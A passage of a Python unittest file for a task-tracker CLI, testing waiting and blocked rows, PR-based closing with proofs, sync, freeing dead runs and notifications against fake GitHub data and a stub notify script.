        self.assertEqual([(x["task"], x["due"], x["from"], x["check"]) for x in self.waiting()], [("T-101", False, "2099-01-02", "runs/day >= 3 in the ledger")])
        self.assertEqual(self.waiting("--due"), [])
        self.assertIn("WAITING proj-a T-101 | from 2099-01-02 | #13 | Thing | runs/day >= 3 in the ledger", self.tracker("waiting").stdout)

    def test_110c_wait_refuses_an_unmerged_pr_a_bad_date_and_a_done_row(self):
        self.put([row("T-101", status="Building", PR="#14"), row("T-102", status="Done", PR="#13")])
        for args, msg in ((["T-101", "--pr", "14"], "not a merged PR"), (["T-101", "--pr", "13", "--from", "12-11"], "YYYY-MM-DD"),
                          (["T-102", "--pr", "13"], "is Done")):
            r = self.tracker("wait", *args, "--check", "x")
            self.assertEqual(r.returncode, 2, args)
            self.assertIn(msg, r.stderr)

    def test_110d_waiting_lists_a_due_row_and_an_old_parked_merged_row(self):
        self.put([row("T-101", status="Waiting", PR="#13", Updated=ago(1), **{"Next step": "verify after deploy: from 2020-01-01: rows > 0"}),
                  row("T-103", status="Parked", PR="#13", Blocker="parked 2026-12-08: 7-day check"), row("T-104", status="Parked", Blocker="parked: later")])
        got = {x["task"]: (x["kind"], x["due"], x["check"]) for x in self.waiting("--due")}
        self.assertEqual(got, {"T-101": ("waiting", True, "rows > 0"), "T-103": ("parked", True, "7-day ledger proof after deploy")})
        self.assertIn("PARKED (re-file: tracker wait) proj-a T-103 | due | #13", self.tracker("waiting").stdout)

    def test_110e_done_closes_an_unheld_waiting_row_only_on_a_merged_pr(self):
        self.put([row("T-101", status="Waiting", PR="#13", **{"Next step": "verify after deploy: from 2020-01-01: rows > 0"}),
                  row("T-102", status="Building", Holder="someone:run:x", Updated=ago(1))])
        r = self.tracker("done", "T-101", "--pr", "14")
        self.assertEqual(r.returncode, 2)
        self.assertIn("not a merged PR", r.stderr)
        conf = os.path.join(self.d, "conf", "proj-a.conf")
        pid = subprocess.run([sys.executable, TRACKER, "prove", "T-101", "--conf", conf, "--", sys.executable, "-c", "print('rows=5')"],
                             cwd=os.path.join(self.d, "cwd"), env={**self.env, "TRACKER_ENV": "laptop", "TRACKER_RUN": "runA"},
                             capture_output=True, text=True).stdout.strip()
        r = self.tracker("done", "T-101", "--pr", "13", "--proof", pid)
        self.assertEqual(r.returncode, 0, r.stderr)
        got = self.rows()["T-101"]
        self.assertEqual((got["Status"], got["Next step"], got["PR"]), ("Done", "", "#13"))
        self.assertEqual(self.tracker("done", "T-102", "--pr", "13").returncode, 5)  # someone else's live row stays theirs


    def test_110f_done_takes_another_repos_merged_pr_or_a_reasoned_no_pr(self):
        """2026-12-09: agent-setup work merged in the scripts repo (T-43, scripts#118) and a VPS binary swap had no PR (T-41)."""
        self.put([row("T-101", status="Parked"), row("T-102", status="Parked"), row("T-103", status="Parked")], header=HEADER + ["Notes"])
        writef(os.path.join(self.fake, "xmerged.json"), json.dumps({"acme/scripts#118": "2026-12-09T10:00:00Z"}))
        r = self.tracker("done", "T-101", "--pr", "acme/scripts#119")
        self.assertEqual(r.returncode, 2)
        self.assertIn("acme/scripts#119 is not a merged PR", r.stderr)
        conf = os.path.join(self.d, "conf", "proj-a.conf")
        env_a = {**self.env, "TRACKER_ENV": "laptop", "TRACKER_RUN": "runA"}
        p1 = subprocess.run([sys.executable, TRACKER, "prove", "T-101", "--conf", conf, "--", sys.executable, "-c", "print('ok')"],
                            cwd=os.path.join(self.d, "cwd"), env=env_a, capture_output=True, text=True).stdout.strip()
        p2 = subprocess.run([sys.executable, TRACKER, "prove", "T-102", "--conf", conf, "--", sys.executable, "-c", "print('ok')"],
                            cwd=os.path.join(self.d, "cwd"), env=env_a, capture_output=True, text=True).stdout.strip()
        self.assertEqual(self.tracker("done", "T-101", "--pr", "acme/scripts#118", "--proof", p1).returncode, 0)
        self.assertEqual(self.tracker("done", "T-102", "--pr", "acme/scripts118").returncode, 2)  # repo without its #
        self.assertEqual(self.tracker("done", "T-102").returncode, 2)  # neither flag
        self.assertEqual(self.tracker("done", "T-102", "--no-pr", "upgraded").returncode, 2)  # no proof
        self.assertEqual(self.tracker("done", "T-102", "--pr", "13", "--no-pr", "x" * 30).returncode, 2)  # both
        r = self.tracker("done", "T-102", "--no-pr", "gh 2.105.0 on the VPS; gh pr edit rc=0 in 9 repos", "--proof", p2)
        self.assertEqual(r.returncode, 0, r.stderr)
        got = self.rows()
        self.assertEqual((got["T-101"]["Status"], got["T-101"]["PR"]), ("Done", "acme/scripts#118"))
        self.assertEqual((got["T-102"]["Status"], got["T-102"]["PR"]), ("Done", "none"))
        self.assertIn("Done without PR", got["T-102"]["Notes"])
        self.assertIn("gh pr edit rc=0 in 9 repos", got["T-102"]["Notes"])
        self.assertEqual(self.rows()["T-103"]["Status"], "Parked")


class WaitingSync(Sandbox):
    """T-200: `tracker sync` must keep a Waiting row's verify-after-deploy Next step and must not flip a Waiting row back to Done."""

    def test_200a_part_of_sync_and_pr_body_edit_keep_waiting_verify_next(self):
        merged_now = dt.datetime.now(dt.timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")
        prs_path = os.path.join(self.fake, "prs.json")
        writef(prs_path, json.dumps([
            {"number": 17, "headRefName": "feat/t101-thing", "mergedAt": merged_now,
             "body": "Part of T-101\nLeft: initial leftover text\n"},
        ]))
        self.put([row("T-101", status="Building", PR="#17", Updated=ago(10)), row("T-102")])
        r = self.tracker("wait", "T-101", "--pr", "17", "--check", "check /health on prod", "--from", "2099-01-02")
        self.assertEqual(r.returncode, 0, r.stderr)
        expected = "verify after deploy: from 2099-01-02: check /health on prod"
        self.assertEqual(self.rows()["T-101"]["Next step"], expected)

        # First sync right after wait (same minute as merge) must preserve Waiting and Next step.
        s1 = self.tracker("sync")
        self.assertEqual(s1.returncode, 0, s1.stderr)
        self.assertEqual(s1.stdout.strip(), "nothing to sync")
        got = self.rows()["T-101"]
        self.assertEqual((got["Status"], got["PR"], got["Next step"]), ("Waiting", "#17", expected))

        # Editing the PR body's Left: line later (and a second Part-of PR merging) must not overwrite Next step or PR.
        writef(prs_path, json.dumps([
            {"number": 17, "headRefName": "feat/t101-thing", "mergedAt": merged_now,
             "body": "Part of T-101\nLeft: edited leftover text after wait\n"},
            {"number": 18, "headRefName": "feat/t101-followup", "mergedAt": dt.datetime.now(dt.timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ"),
             "body": "Part of T-101\nLeft: second pr leftover\n"},
        ]))
        s2 = self.tracker("sync")
        self.assertEqual(s2.returncode, 0, s2.stderr)
        self.assertEqual(s2.stdout.strip(), "nothing to sync")
        got = self.rows()["T-101"]
        self.assertEqual((got["Status"], got["PR"], got["Next step"]), ("Waiting", "#17", expected))

        # Waiting row must not become a leftover or block claiming another task.
        nxt = json.loads(self.tracker("next", "--json").stdout)
        self.assertEqual(([x["task"] for x in nxt["waiting"]], nxt["leftover"], nxt["next"]["task"]), (["T-101"], [], "T-102"))
        self.assertEqual(self.tracker("claim", "T-102").returncode, 0)

    def test_200b_reopened_and_hand_set_waiting_rows_stay_waiting_through_sync(self):
        self.put([
            row("T-101", status="Done", PR="#1570", Updated="2026-12-23T10:00Z"),
            row("T-102", status="Done", PR="#1571", Updated="2026-12-23T10:00Z"),
            row("T-103", status="Done", PR="#1572", Updated="2026-12-23T10:00Z"),
            row("T-104", status="Waiting", PR="", Updated="2026-12-23T10:05Z", **{"Next step": "wait for staging"}),
        ])
        pid = subprocess.run(
            [sys.executable, TRACKER, "prove", "T-103", "--conf", os.path.join(self.d, "conf", "proj-a.conf"),
             "--", sys.executable, "-c", "print('ok')"],
            cwd=os.path.join(self.d, "cwd"),
            env={**self.env, "TRACKER_ENV": "laptop", "TRACKER_RUN": "runA"},
            capture_output=True, text=True,
        ).stdout.strip()
        self.assertRegex(pid, r"^p-[0-9a-f]{8}$")
        merged_same_min = dt.datetime.now(dt.timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")
        prs_path = os.path.join(self.fake, "prs.json")
        prs = [
            {"number": 1570, "headRefName": "feat/t101-closes", "mergedAt": "2026-12-23T10:00:00Z",
             "body": "Closes T-101\n"},
            {"number": 1571, "headRefName": "feat/t102-part", "mergedAt": merged_same_min,
             "body": "Part of T-102\nLeft: check rows on prod\n"},
            {"number": 1572, "headRefName": "feat/t103-proved", "mergedAt": "2026-12-23T10:00:00Z",
             "body": "Closes T-103\nVerify after deploy: ping\n"},
            {"number": 1573, "headRefName": "feat/t104-hand", "mergedAt": "2026-12-23T10:00:00Z",
             "body": "Closes T-104\n"},
        ]
        writef(prs_path, json.dumps(prs))
        for tid, prn in (("T-101", "1570"), ("T-102", "1571"), ("T-103", "1572")):
            self.assertEqual(self.tracker("reopen", tid).returncode, 0)
            self.assertEqual(self.tracker("wait", tid, "--pr", prn, "--check", f"re-check {tid}", "--from", "2099-01-05").returncode, 0)

        s = self.tracker("sync")
        self.assertEqual(s.returncode, 0, s.stderr)
        self.assertEqual(s.stdout.strip(), "nothing to sync")
        rows = self.rows()
        for tid, prn in (("T-101", "#1570"), ("T-102", "#1571"), ("T-103", "#1572")):
            self.assertEqual(
                (rows[tid]["Status"], rows[tid]["PR"], rows[tid]["Next step"]),
                ("Waiting", prn, f"verify after deploy: from 2099-01-05: re-check {tid}"),
            )
        self.assertEqual((rows["T-104"]["Status"], rows["T-104"]["Next step"]), ("Waiting", "wait for staging"))

        # A newer Closes PR merged after the wait still closes the task.
        future = (dt.datetime.now(dt.timezone.utc) + dt.timedelta(minutes=5)).strftime("%Y-%m-%dT%H:%M:%SZ")
        prs.append({"number": 1580, "headRefName": "feat/t101-fix", "mergedAt": future, "body": "Closes T-101\n"})
        writef(prs_path, json.dumps(prs))
        s2 = self.tracker("sync")
        self.assertEqual(s2.returncode, 0, s2.stderr)
        self.assertEqual((self.rows()["T-101"]["Status"], self.rows()["T-101"]["PR"]), ("Done", "#1580"))

    def test_200c_earlier_part_of_does_not_overwrite_waiting_from_closes_in_same_sync(self):
        self.put([row("T-101", status="Building", PR="", Updated="2026-12-23T08:00Z")])
        writef(os.path.join(self.fake, "prs.json"), json.dumps([
            {"number": 10, "headRefName": "feat/t101-part", "mergedAt": "2026-12-23T09:00:00Z",
             "body": "Part of T-101\nLeft: build ui\n"},
            {"number": 11, "headRefName": "feat/t101-done", "mergedAt": "2026-12-23T10:00:00Z",
             "body": "Closes T-101\nVerify after deploy: curl /ok\n"},
        ]))
        s = self.tracker("sync")
        self.assertEqual(s.returncode, 0, s.stderr)
        got = self.rows()["T-101"]
        self.assertEqual((got["Status"], got["PR"], got["Next step"]), ("Waiting", "#11", "verify after deploy: curl /ok"))

    def test_200d_sync_closes_waiting_row_once_usable_proof_lands(self):
        self.put([row("T-101", "With check")])
        writef(os.path.join(self.fake, "prs.json"), json.dumps([
            {"number": 60, "headRefName": "feat/t101-code", "mergedAt": "2026-12-23T10:00:00Z",
             "body": "Closes T-101\nVerify after deploy: curl /ping\n"},
        ]))
        s1 = self.tracker("sync")
        self.assertEqual(s1.returncode, 0, s1.stderr)
        got = self.rows()["T-101"]
        self.assertEqual((got["Status"], got["PR"], got["Next step"]), ("Waiting", "#60", "verify after deploy: curl /ping"))

        pid = subprocess.run(
            [sys.executable, TRACKER, "prove", "T-101", "--conf", os.path.join(self.d, "conf", "proj-a.conf"),
             "--", sys.executable, "-c", "print('ok')"],
            cwd=os.path.join(self.d, "cwd"),
            env={**self.env, "TRACKER_ENV": "laptop", "TRACKER_RUN": "runA"},
            capture_output=True, text=True,
        ).stdout.strip()
        self.assertRegex(pid, r"^p-[0-9a-f]{8}$")

        s2 = self.tracker("sync")
        self.assertEqual(s2.returncode, 0, s2.stderr)
        got = self.rows()["T-101"]
        self.assertEqual((got["Status"], got["PR"], got["Next step"]), ("Done", "#60", ""))

    def test_200e_waiting_without_verify_next_still_takes_newer_part_of_pr(self):
        self.put([row("T-101", status="Waiting", PR="", Branch="feat/t101-ui", Updated="2026-12-23T09:00Z",
                      **{"Next step": "wait for staging"})])
        writef(os.path.join(self.fake, "prs.json"), json.dumps([
            {"number": 30, "headRefName": "feat/t101-ui", "mergedAt": "2026-12-23T10:00:00Z",
             "body": "Part of T-101\nLeft: wire the UI\n"},
        ]))
        s = self.tracker("sync")
        self.assertEqual(s.returncode, 0, s.stderr)
        got = self.rows()["T-101"]
        self.assertEqual((got["Status"], got["PR"], got["Next step"]), ("Waiting", "#30", "wire the UI"))


class StaleBlocked(Sandbox):
    """T-108, 2026-12-09: rows stayed Blocked after the task they waited on closed (a dependency written as a block), after his
    answer was added as a note, and after the code merged with only a check left. A card was even filed Blocked by its own quote."""
    ASK = HEADER + ["Asked", "Default", "Reversible", "Notes"]

    def block(self, text, *extra):
        return self.tracker("block", "T-101", text, "--needs", "founder", "--class", "access", "--default", "keep it", "--why", "access", *extra)

    def other(self, rows):
        writef(os.path.join(self.d, "conf", "other.conf"), "TRACKER_REPO=acme/tracker\nTRACKER_PATH=other.csv\nCODE_REPO=acme/api\nWORK_BASE=main\n")
        writef(os.path.join(self.fake, "other.csv"), render(rows))

    def test_108a_block_naming_a_task_is_refused_with_the_depends_on_command(self):
        self.other([row("T-9")])
        for text, ids in (("waits for T-102 to merge", "T-102"), ("needs other:T-9 shipped first", "other:T-9"),
                          ("blocked until other T-9 lands and T-102", "other:T-9 T-102")):
            self.put([row("T-101"), row("T-102")], header=self.ASK)
            before = readf(os.path.join(self.fake, "tracker.csv"), "rb")
            r = self.block(text)
            self.assertEqual(r.returncode, 2, text)
            self.assertIn(f'tracker set T-101 --field "Depends on" --value "{ids}"', r.stderr)
            self.assertEqual(readf(os.path.join(self.fake, "tracker.csv"), "rb"), before)
        self.assertEqual(self.log("notify.log"), "")
        self.put([row("T-101")], header=self.ASK)  # its own id is not a dependency (T-177: but a phone card cannot show it)
        r = self.block("T-101 needs the DNS login")
        self.assertNotIn("Depends on", r.stderr)
        self.assertIn("Telegram card", r.stderr)

    def test_108b_sync_releases_a_block_whose_tasks_are_all_done(self):
        self.other([row("T-9", status="Done")])
        blk = lambda t, text, **kw: row(t, status="Blocked", Blocker=f"needs founder: {text}", Asked=ago(50), Default="d", Reversible="no", Notes="n", **kw)
        self.put([blk("T-101", "waits for T-110 and other:T-9"), blk("T-102", "waits for T-111"), blk("T-103", "T-110 done, then the API key"),
                  blk("T-104", "which layout?"), blk("T-105", "after other T-9", Branch="feat/t105-x"),
                  row("T-110", status="Done"), row("T-111", status="In review")], header=self.ASK)
        r = self.tracker("sync")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("T-101 Blocked -> Not started (auto-released: T-110, other:T-9 Done)", r.stdout)
        self.assertIn("T-105 Blocked -> Building (auto-released: other:T-9 Done)", r.stdout)
        got = self.rows()
        self.assertEqual((got["T-101"]["Status"], got["T-101"]["Blocker"], got["T-101"]["Asked"]), ("Not started", "", ""))
        self.assertRegex(got["T-101"]["Notes"], r"^n\nAnswer \d{4}-\d\d-\d\d: auto-released: T-110, other:T-9 Done$")
        self.assertEqual([got[t]["Status"] for t in ("T-102", "T-103", "T-104")], ["Blocked"] * 3)  # a task open, a key, no task
        self.assertEqual(self.tracker("sync").stdout.strip(), "nothing to sync")

    def test_108c_an_answer_note_unblocks_in_the_same_write(self):
        self.put([row("T-101", status="Blocked", Blocker="needs founder: which layout?", Asked=ago(5), Default="grid", Reversible="yes", Notes="n"),
                  row("T-102", status="Building", Notes="n")], header=self.ASK)
        r = self.tracker("note", "T-101", "use the grid", "--label", "Answer")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(r.stdout.strip(), "noted and unblocked T-101: Not started, ready for the next build")
        got = self.rows()["T-101"]
        self.assertEqual((got["Status"], got["Blocker"], got["Default"]), ("Not started", "", ""))
        self.assertRegex(got["Notes"], r"Answer \d{4}-\d\d-\d\d: use the grid$")
        self.assertEqual(self.log("gh.log").count("-X PUT"), 1)
        self.assertEqual(self.tracker("note", "T-102", "fyi", "--label", "Answer").stdout.strip(), "noted T-102")
        self.assertEqual(self.rows()["T-102"]["Status"], "Building")

    def test_339_his_question_back_keeps_the_row_blocked_and_stamps_it(self):
        old = "2026-12-01T00:00Z"
        self.put([row("T-101", status="Blocked", Blocker="needs founder: buy the plan?", Asked=ago(5), Updated=old, Notes="n"),
                  row("T-102", status="Blocked", Blocker="needs founder: buy it?", Asked=ago(5), Updated=old, Notes="n")], header=self.ASK)
        r = self.tracker("note", "T-101", "founder on Telegram: why do we need it?", "--label", "Founder asks")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(self.tracker("note", "T-102", "seen at f.txt:1", "--label", "Evidence").returncode, 0)
        got = self.rows()
        self.assertEqual((got["T-101"]["Status"], got["T-101"]["Blocker"]), ("Blocked", "needs founder: buy the plan?"))
        self.assertRegex(got["T-101"]["Notes"], r"Founder asks \d{4}-\d\d-\d\d: founder on Telegram: why do we need it\?$")
        self.assertGreater(got["T-101"]["Updated"], old)
        self.assertEqual(got["T-102"]["Updated"], old)   # an ordinary note does not wake the lead

    def test_108d_a_check_after_a_merged_pr_goes_to_verify_after_deploy(self):
        writef(os.path.join(self.fake, "prs.json"), json.dumps([{"number": 13, "headRefName": "feat/t101-thing", "mergedAt": "2026-10-30T11:00:00Z",
                                                                  "body": "Part of T-101\nLeft: wire the cron\n"}]))
        self.put([row("T-101", status="Building", Branch="feat/t101-thing", PR="#13"), row("T-102")], header=self.ASK)
        r = self.block("only the check on the QA API is left; the build has no QA access")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("verify-after-deploy", r.stdout)
        got = self.rows()["T-101"]
        self.assertEqual((got["Status"], got["PR"], got["Blocker"], got["Asked"], got["Holder"]), ("In review", "#13", "", "", ""))
        self.assertEqual(got["Next step"], "verify after deploy: only the check on the QA API is left; the build has no QA access")
        self.assertEqual(self.log("notify.log"), "")
        self.put([dict(got, Updated=ago(30)), row("T-102")], header=self.ASK)  # past the lease it waits, it is not a leftover to build
        d = json.loads(self.tracker("next", "--json").stdout)
        self.assertEqual(([w["task"] for w in d["waiting"]], d["next"].get("task")), (["T-101"], "T-102"))
        # a PR named in the text counts; a check that needs his keys, or with no merged PR, is still his
        self.put([row("T-101", status="Building")], header=self.ASK)
        self.assertIn("verify-after-deploy", self.block("code merged in #13, confirm it on prod").stdout)
        for text, pr in (("confirm it with the live API key", "#13"), ("confirm it on prod", "#14")):
            self.put([row("T-101", status="Building", PR=pr)], header=self.ASK)
            self.assertEqual(self.block(text).returncode, 0)
            self.assertEqual(self.rows()["T-101"]["Status"], "Blocked", text)

    def test_108f_a_check_only_block_needs_no_founder_ask_flags(self):
        # live 2026-12-09: re-blocking bh-morning T-551 ("only the QA check is left", merged #232) was refused for --class, then
        # for --default, before the route that asks nobody; the builder gave up and the row stayed his
        writef(os.path.join(self.fake, "prs.json"), json.dumps([{"number": 13, "headRefName": "feat/t101-thing", "mergedAt": "2026-10-30T11:00:00Z",
                                                                  "body": "Part of T-101\n"}]))
        self.put([row("T-101", status="Building", Branch="feat/t101-thing", PR="#13")], header=self.ASK)
        r = self.tracker("block", "T-101", "Code merged in #13. Only the QA API check is left.", "--needs", "founder")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(self.rows()["T-101"]["Status"], "In review")
        # not routable: the gates still apply
        self.put([row("T-101", status="Building", PR="#14")], header=self.ASK)
        r = self.tracker("block", "T-101", "Only the QA API check is left.", "--needs", "founder")
        self.assertEqual(r.returncode, 2)
        self.assertIn("--class", r.stderr)

    def test_108g_only_an_access_check_is_routed_a_send_or_data_question_stays_his(self):
        writef(os.path.join(self.fake, "prs.json"), json.dumps([{"number": 13, "headRefName": "feat/t101-thing", "mergedAt": "2026-10-30T11:00:00Z",
                                                                  "body": "Part of T-101\nLeft: wire the cron\n"}]))
        for cls, why, text in (("send", "send", "confirm the email text before I send it to the client"),
                               ("irreversible", "data", "confirm I can drop the old jobs table"),
                               ("personal", "personal", "confirm which name goes on the invoice")):
            self.put([row("T-101", status="Building", Branch="feat/t101-thing", PR="#13")], header=self.ASK)
            r = self.tracker("block", "T-101", text, "--needs", "founder", "--class", cls, "--default", "wait", "--why", why)
            self.assertEqual(r.returncode, 0, r.stderr)
            self.assertNotIn("verify-after-deploy", r.stdout, cls)
            self.assertEqual(self.rows()["T-101"]["Status"], "Blocked", cls)

    def test_108h_a_classless_send_or_drop_question_is_not_routed(self):
        writef(os.path.join(self.fake, "prs.json"), json.dumps([{"number": 13, "headRefName": "feat/t101-thing", "mergedAt": "2026-10-30T11:00:00Z",
                                                                  "body": "Part of T-101\n"}]))
        for text in ("confirm the email text before I send it to the client", "confirm I can drop the old jobs table"):
            self.put([row("T-101", status="Building", Branch="feat/t101-thing", PR="#13")], header=self.ASK)
            r = self.tracker("block", "T-101", text, "--needs", "founder")
            self.assertEqual(r.returncode, 2, text)
            self.assertIn("--class", r.stderr, text)
            self.assertEqual(self.rows()["T-101"]["Status"], "Building", text)

    def test_108e_add_ignores_a_gate_in_single_quotes(self):
        self.put([row("T-101", **{"Acceptance criteria": "x"})], header=HEADER + ["Acceptance criteria"])
        r = self.tracker("add", "--type", "chore", "Quoted", "--notes", "Make `block` refuse text like 'needs stakeholder: approve T-3'. Done when it is refused")
        self.assertEqual(r.stdout.splitlines()[0], "added T-102: Quoted", r.stdout)
        r = self.tracker("add", "--type", "chore", "Gated", "--notes", "Refund flow; needs the founder's ok on fees")
        self.assertIn("waits on a decision", r.stdout.splitlines()[0])


class FreeRun(Sandbox):
    """T-104: a run that ended on a limit frees its held rows at once, so the dispatcher restarts them on another account."""

    def test_80_free_run_releases_only_the_dead_runs_rows(self):
        dead = "9e88fcc3-420a-4c2b-99f3-9da59ebf3a15"
        self.put([row("T-101", status="Building", Holder=f"vps:{dead}:abc", Environment="vps", Run=dead, Branch="feat/t101-x",
                      Updated=ago(0.5), **{"Next step": "write tests"}),
                  row("T-102", status="Building", Holder="vps:11112222-aaaa:def", Environment="vps", Run="11112222-aaaa",
                      Branch="feat/t102-y", Updated=ago(0.5))])
        self.assertIn("HELD", self.tracker("next").stdout)
        r = self.tracker("free-run", "9e88fcc3", "--why", "failed:limit")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(r.stdout.strip(), "freed T-101 (run 9e88fcc3)")
        got = self.rows()
        self.assertEqual((got["T-101"]["Holder"], got["T-101"]["Run"], got["T-101"]["Status"], got["T-101"]["Branch"]),
                         ("", "", "Building", "feat/t101-x"))
        self.assertIn("run 9e88fcc3 ended (failed:limit); resume: write tests", got["T-101"]["Next step"])
        self.assertEqual(got["T-102"]["Run"], "11112222-aaaa")
        self.assertIn("LEFTOVER T-101", self.tracker("next").stdout)
        self.assertEqual(self.tracker("free-run", "9e88fcc3").stdout.strip(), "freed nothing (run 9e88fcc3)")
        self.assertEqual(self.tracker("free-run", "../x").returncode, 2)


class NoEmptyWrites(Sandbox):
    """T-207: `tracker next` must not write when nothing changed, and apply_sync picks only the newest Part-of PR per row."""

    def puts(self):
        return self.log("gh.log").count("-X PUT")

    def two_part_of_prs(self, newer_first):
        older = {"number": 10, "headRefName": "feat/t101-thing", "mergedAt": "2026-10-30T10:00:00Z",
                 "body": "Part of T-101\nLeft: old step\n"}
        newer = {"number": 20, "headRefName": "feat/t101-thing", "mergedAt": "2026-10-30T12:00:00Z",
                 "body": "Part of T-101\nLeft: new step\n"}
        return [newer, older] if newer_first else [older, newer]

    def test_207a_two_merged_part_of_prs_next_twice_quiet_second_call(self):
        for newer_first in (True, False):
            with self.subTest(newer_first=newer_first):
                prs = self.two_part_of_prs(newer_first)
                writef(os.path.join(self.fake, "prs.json"), json.dumps(prs))
                # Already on the newer PR: both next calls on a quiet tracker must make 0 writes and emit no Part of merged line.
                self.put([row("T-101", status="Building", Branch="feat/t101-thing", PR="#20",
                              Updated="2026-10-30T09:00Z", **{"Next step": "new step"})])
                p0 = self.puts()
                r1 = self.tracker("next")
                r2 = self.tracker("next")
                self.assertEqual((r1.returncode, r2.returncode), (0, 0), r1.stderr + r2.stderr)
                self.assertEqual(self.puts(), p0, r1.stderr + r2.stderr)
                self.assertNotIn("Part of merged", r1.stdout + r1.stderr)
                self.assertNotIn("Part of merged", r2.stdout + r2.stderr)
                got = self.rows()["T-101"]
                self.assertEqual((got["PR"], got["Next step"]), ("#20", "new step"))

                # Starting from no PR: first call writes only the newer PR, second call writes nothing.
                self.put([row("T-101", status="Building", Branch="feat/t101-thing", Updated="2026-10-30T09:00Z")])
                p1 = self.puts()
                r1 = self.tracker("next")
                self.assertEqual(r1.returncode, 0, r1.stderr)
                self.assertEqual(self.puts(), p1 + 1)
                self.assertIn("#20 Part of merged", r1.stderr)
                self.assertNotIn("#10 Part of merged", r1.stderr)
                r2 = self.tracker("next")
                self.assertEqual(r2.returncode, 0, r2.stderr)
                self.assertEqual(self.puts(), p1 + 1)
                self.assertNotIn("Part of merged", r2.stdout + r2.stderr)
                got = self.rows()["T-101"]
                self.assertEqual((got["PR"], got["Next step"]), ("#20", "new step"))

                # Direct apply_sync check: order of prs passed to apply_sync must not flip the row.
                mod = load_module()
                cfg = mod.load_conf(argparse.Namespace(conf=os.path.join(self.d, "conf", "proj-a.conf"), project=None))
                t = mod.Table(readf(os.path.join(self.fake, "tracker.csv")), cfg)
                self.assertEqual(mod.apply_sync(t, prs), [])
                self.assertEqual((t.get(t.find("T-101"), "PR"), t.get(t.find("T-101"), "Next step")), ("#20", "new step"))

    def test_207b_mutate_skips_put_when_bytes_unchanged(self):
        self.put([row("T-101", status="Building", PR="#10")])
        mod = load_module()
        cfg = mod.load_conf(argparse.Namespace(conf=os.path.join(self.d, "conf", "proj-a.conf"), project=None))
        old_path = os.environ.get("PATH", "")
        old_fake = os.environ.get("FAKE_GH_DIR")
        os.environ["PATH"] = self.env["PATH"]
        os.environ["FAKE_GH_DIR"] = self.fake
        try:
            def flip_and_back(t):
                rec = t.find("T-101")
                t.set(rec, "PR", "#99")
                t.set(rec, "PR", "#10")
                return True, "payload"

            p0 = self.puts()
            payload, table = mod.mutate(cfg, "noop flip", flip_and_back)
            self.assertEqual(self.puts(), p0)
            self.assertEqual(payload, "payload")
            self.assertEqual(table.get(table.find("T-101"), "PR"), "#10")
        finally:
            os.environ["PATH"] = old_path
            if old_fake is None:
                os.environ.pop("FAKE_GH_DIR", None)
            else:
                os.environ["FAKE_GH_DIR"] = old_fake

    def test_207c_next_writes_merged_closes_pr(self):
        self.put([row("T-101")])
        writef(os.path.join(self.fake, "prs.json"), json.dumps([
            {"number": 31, "headRefName": "feat/t101-done", "mergedAt": "2026-10-30T10:15:42Z", "body": "Closes T-101\n"}
        ]))
        p0 = self.puts()
        r = self.tracker("next")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(self.puts(), p0 + 1)
        got = self.rows()["T-101"]
        self.assertEqual((got["Status"], got["PR"]), ("Done", "#31"))
        self.assertEqual(self.tracker("next").returncode, 0)
        self.assertEqual(self.puts(), p0 + 1)

    def test_207d_next_writes_released_block(self):
        hdr = HEADER + ["Asked", "Default", "Reversible", "Notes"]
        self.put([row("T-101", status="Blocked", Blocker="needs founder: waits for T-110", Asked=ago(50),
                      Default="d", Reversible="no", Notes="n"),
                  row("T-110", status="Done")], header=hdr)
        p0 = self.puts()
        r = self.tracker("next")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(self.puts(), p0 + 1)
        got = self.rows()["T-101"]
        self.assertEqual((got["Status"], got["Blocker"]), ("Not started", ""))
        self.assertEqual(self.tracker("next").returncode, 0)
        self.assertEqual(self.puts(), p0 + 1)

    def test_207e_next_writes_newer_part_of_pr(self):
        writef(os.path.join(self.fake, "prs.json"), json.dumps(self.two_part_of_prs(newer_first=False)))
        self.put([row("T-101", status="Building", Branch="feat/t101-thing", PR="#10",
                      Updated="2026-10-30T09:00Z", **{"Next step": "old step"})])
        p0 = self.puts()
        r1 = self.tracker("next")
        self.assertEqual(r1.returncode, 0, r1.stderr)
        self.assertEqual(self.puts(), p0 + 1)
        self.assertIn("#20 Part of merged", r1.stderr)
        self.assertNotIn("#10 Part of merged", r1.stderr)
        got = self.rows()["T-101"]
        self.assertEqual((got["PR"], got["Next step"]), ("#20", "new step"))
        r2 = self.tracker("next")
        self.assertEqual(r2.returncode, 0, r2.stderr)
        self.assertEqual(self.puts(), p0 + 1)
        self.assertNotIn("Part of merged", r2.stdout + r2.stderr)

    def test_208_notify_kinds_and_logged_queued_accepted(self):
        cn = os.path.join(self.bin, "claude-notify")
        writef(cn, '#!/usr/bin/env bash\n'
                   'echo "ARGS: $*" >> "$FAKE_GH_DIR/cn.log"\n'
                   'cat >> "$FAKE_GH_DIR/cn.log"\n'
                   'echo "---" >> "$FAKE_GH_DIR/cn.log"\n'
                   'if [[ "$*" == *"--kind alert"* ]]; then echo queued; else echo logged; fi\n')
        os.chmod(cn, 0o755)
        self.conf_extra = f"NOTIFY_CMD={cn}\n"
        self.write_conf()
        hdr = HEADER + ["Asked", "Default", "Reversible", "Class", "Notes"]
        # 1. cmd_block -> --kind alert, accepts queued
        self.put([row("T-101", "Alpha"),
                  row("T-102", "Beta", status="Blocked", Blocker="needs founder: pick colour",
                      Asked=ago(80), Default="blue", Reversible="yes"),
                  row("T-103", "Gamma", status="Blocked", Blocker="needs founder: approve budget",
                      Asked=ago(2), Default="wait", Reversible="no")], header=hdr)
        self.assertEqual(self.tracker("claim", "T-101").returncode, 0)
        wt = os.path.join(self.clones["a"], ".claude", "worktrees", "feat-t101-alpha")
        r = self.tracker("block", "T-101", "need login", "--needs", "stakeholder", "--default", "skip it", cwd=wt)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertNotIn("not notified", r.stderr)
        self.assertIn("notified", r.stdout)
        # 2. DEFAULT TAKEN -> --kind log, accepts logged
